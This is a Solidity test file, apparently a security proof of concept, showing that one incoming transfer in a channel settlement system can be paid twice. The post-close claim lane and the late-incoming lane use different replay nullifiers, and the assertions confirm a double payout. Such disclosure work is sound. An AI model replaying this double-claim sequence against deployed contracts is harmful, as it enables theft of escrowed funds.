// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {LateIncomingLifecycleTest} from "./LateIncomingLifecycle.t.sol";
import {ChannelSettlementManager} from "../src/ChannelSettlementManager.sol";

/// PoC: one imported-but-unallocated incoming is paid twice, once per lane. The lanes key their
/// replay guards on different values (IMCK shared-native nullifier vs the Balance-tree receive
/// nullifier) and neither consults the other's mapping.
///
/// Manager, materializer and escrow are production code; only the MLE adapters are mocked, as in
/// every existing test. The real proofs are shown constructible by
/// `receive_transfer_circuit.rs::tests::late_incoming_composes_real_receive_and_recipient_binding`.
contract PoCDoubleClaimTest is LateIncomingLifecycleTest {
    function test_sameIncomingIsPaidByBothLanes() public {
        uint64 A = 7;
        bytes32 txHash = keccak256("poc incoming tx");
        bytes32 receiverPkG = keccak256("poc receiver key");
        address who = alice;
        uint32 asset = 0;

        bytes32 closeId = manager.finalizedCloseIntentDigest();
        // The manager recomputes this same value; it is the post-close lane's replay key.
        bytes32 sharedNative =
            keccak256(abi.encodePacked(bytes4(0x494d434b), closeId, txHash, receiverPkG));

        // ---- Lane 1: post-close claim (version-2 statement) --------------------------------
        uint256[] memory pi = new uint256[](58);        _word(pi, 0, closeId);
        pi[8] = uint32(CHANNEL_ID);
        _word(pi, 9, txHash);
        _word(pi, 17, receiverPkG);
        for (uint256 i; i < 5; ++i) pi[25 + i] = uint32(uint160(who) >> (128 - 32 * i));
        _word(pi, 30, sharedNative);
        pi[38] = uint64(A) >> 32;
        pi[39] = uint32(A);
        _word(pi, 40, manager.finalizedBalanceStateH1());
        _word(pi, 48, manager.finalizedSettledTxAccumulatorRoot());
        pi[56] = asset;
        pi[57] = 2;

        uint256 creditsBefore = manager.withdrawalCredits(asset, who);
        manager.submitPostCloseClaim(
            ChannelSettlementManager.PostCloseClaim({
                closeIntentDigest: closeId,
                incomingTxHash: txHash,
                receiverPkG: receiverPkG,
                recipient: who,
                amount: A,
                tokenIndex: asset
            }),
            abi.encode(pi)
        );
        assertEq(manager.withdrawalCredits(asset, who) - creditsBefore, A, "lane 1 paid A");

        // ---- Lane 2: late incoming for the SAME tx and amount ------------------------------
        bytes32 prev = materializer.lateBalanceStateCommitment(uint32(CHANNEL_ID));
        bytes32 receiveNullifier = keccak256("poc receive nullifier");
        assertTrue(receiveNullifier != sharedNative, "lanes must key on different values");
        materializer.claimLateIncoming(
            manager,
            _proof(prev, keccak256(abi.encode(prev, "poc")), receiveNullifier, who, asset, A)
        );

        // ---- The double payment -----------------------------------------------------------
        assertEq(manager.withdrawalCredits(asset, who) - creditsBefore, 2 * A, "lane 2 paid A again");
        assertEq(manager.lateIncomingFundAmount(asset), A, "cap was raised by the late lane");
        assertEq(manager.totalWithdrawn(asset), 2 * A, "two payouts for one incoming");
    }
}
